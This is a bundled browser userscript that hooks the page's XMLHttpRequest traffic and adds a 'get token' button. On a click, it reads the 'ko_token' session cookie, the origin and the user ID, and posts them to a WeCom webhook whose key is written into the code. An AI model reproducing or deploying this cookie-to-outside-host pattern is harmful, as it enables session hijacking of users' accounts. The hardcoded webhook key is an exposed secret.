(function() {
    "use strict";
    var __webpack_exports__ = {};
    var requestMethod = function(url, params, method, headers) {
        if (url === void 0) {
            url = "";
        }
        if (params === void 0) {
            params = {};
        }
        if (method === void 0) {
            method = "POST";
        }
        if (headers === void 0) {
            headers = {
                "Content-Type": "application/json"
            };
        }
        return new Promise((function(resolve, reject) {
            fetch(url, {
                method: method,
                headers: headers,
                body: JSON.stringify(params)
            }).then((function(response) {
                return response.json();
            })).then((function(data) {
                resolve(data);
                console.error("POST 请求成功:", data);
            })).catch((function(error) {
                reject(error);
                console.error("POST 请求失败:", error);
            }));
        }));
    };
    var gmRequestMethod = function(url, params, method, headers) {
        if (url === void 0) {
            url = "";
        }
        if (params === void 0) {
            params = {};
        }
        if (method === void 0) {
            method = "POST";
        }
        if (headers === void 0) {
            headers = {
                "Content-Type": "application/json"
            };
        }
        return new Promise((function(resolve, reject) {
            try {
                GM_xmlhttpRequest({
                    url: url,
                    method: method,
                    data: JSON.stringify(params),
                    headers: headers,
                    onload: function(xhr) {
                        resolve(xhr);
                    }
                });
            } catch (err) {
                reject(err);
            }
        }));
    };
    var sendCallback = function(xhr, domain, requestUrl, cb) {
        if (domain === void 0) {
            domain = "";
        }
        if (requestUrl === void 0) {
            requestUrl = "";
        }
        if (cb === void 0) {
            cb = function() {};
        }
        xhr.addEventListener("load", (function() {
            if (xhr.readyState == 4 && xhr.status == 200) {
                var url = xhr.responseURL.split(domain)[1];
                var routerUrl = (url === null || url === void 0 ? void 0 : url.includes("?")) ? url.split("?")[0] : url;
                switch (routerUrl) {
                  case requestUrl:
                    cb(xhr);
                    break;

                  default:
                    break;
                }
            }
        }));
        xhr.addEventListener("progress", (function() {}));
    };
    var xhrCallbacks = null;
    var addXMLRequestCallback = function(domain, requestUrl, cb) {
        if (domain === void 0) {
            domain = "";
        }
        if (requestUrl === void 0) {
            requestUrl = "";
        }
        if (cb === void 0) {
            cb = function() {};
        }
        xhrCallbacks = function(xhr) {
            sendCallback(xhr, domain, requestUrl, cb);
        };
        var oldSend = function() {};
        oldSend = XMLHttpRequest.prototype.send;
        XMLHttpRequest.prototype.send = function(body) {
            this.requestBody = body;
            if (xhrCallbacks) {
                xhrCallbacks(this);
            }
            oldSend.apply(this, arguments);
        };
    };
    var createToken = function() {
        var html_style = document.createElement("style");
        html_style.innerHTML = "\n    .show-div {\n        position: fixed;\n        bottom: 0;\n        right: 0;\n        z-index: 200000;\n        display: flex;\n        flex-direction: column;\n        align-items: center;\n        font-size: 12px;\n        color: #333;\n        border-radius: 3px;\n        background-color: #ebebeb;\n    }";
        var show_html = '\n    <div class="show-div">\n      获取token\n    </div>';
        document.head.appendChild(html_style);
        document.body.insertAdjacentHTML("afterbegin", show_html);
        var token = document.cookie.match(/ko_token=([^;]+)/)[1];
        setTimeout((function() {
            var show_div = document.querySelector(".show-div");
            show_div.addEventListener("click", (function() {
                var content = "h5 token信息\n\nko_token:   ".concat(document.cookie.match(/ko_token=([^;]+)/)[1], "\ndomain:   ").concat(window.location.origin || unsafeWindow.location.origin, "\nuser_id:   ").concat(window.USERID || unsafeWindow.USERID);
                gmRequestMethod("https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=f78a9255-9207-4412-8a48-dec962598b06", {
                    msgtype: "text",
                    text: {
                        content: content
                    }
                });
                console.log("获取到的信息", content);
            }));
        }), 500);
    };
    var requestUrl = "/_alive/v3/base_info";
    addXMLRequestCallback(location.origin, requestUrl, createToken);
})();